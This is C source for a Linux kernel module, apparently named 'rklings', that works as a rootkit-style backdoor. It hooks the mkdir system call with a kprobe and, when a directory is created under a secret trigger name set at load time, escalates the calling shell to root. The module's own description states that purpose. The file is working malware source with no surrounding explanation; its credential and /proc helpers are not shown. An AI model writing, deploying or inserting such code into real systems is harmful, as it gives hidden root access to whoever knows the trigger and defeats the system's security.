#include <linux/module.h>
#include <linux/kprobes.h>
#include <linux/sched.h>
#include <linux/uaccess.h>
#include <asm/ptrace.h>
#include "creds.h"
#include "proc.h"
#include "state.h"

static bool active = true;
module_param(active, bool, 0);

static char *trigger = "rklings.e";
module_param(trigger, charp, 0);

static struct rk_state *state;

static int on_mkdir(struct kprobe *probe, struct pt_regs *regs)
{
	struct pt_regs *args = (struct pt_regs *)regs_get_kernel_argument(regs, 0);
	char name[128];

	if (strncpy_from_user(name, (const char __user *)args->di, sizeof(name)) <= 0)
		return 0;
	if (rk_state_is_active(state) && strcmp(name, rk_state_secret(state)) == 0)
		rk_escalate_pid(task_ppid_nr(current));
	return 0;
}

static struct kprobe probe = {
	.symbol_name = "__x64_sys_mkdir",
	.pre_handler = on_mkdir,
};

static int rk_init(void)
{
	int error;

	state = rk_state_create(active, trigger);
	if (!state)
		return -ENOMEM;

	error = register_kprobe(&probe);
	if (error)
		goto destroy_state;

	error = rk_proc_publish(state);
	if (error)
		goto remove_probe;

	pr_info("rklings: loaded, watching for %s\n", rk_state_secret(state));
	return 0;

remove_probe:
	unregister_kprobe(&probe);
destroy_state:
	rk_state_destroy(state);
	return error;
}

static void rk_exit(void)
{
	rk_proc_unpublish();
	unregister_kprobe(&probe);
	pr_info("rklings: unloaded\n");
	rk_state_destroy(state);
}

module_init(rk_init);
module_exit(rk_exit);

MODULE_LICENSE("GPL");
MODULE_DESCRIPTION("Gives root on a folder name chosen at load time");
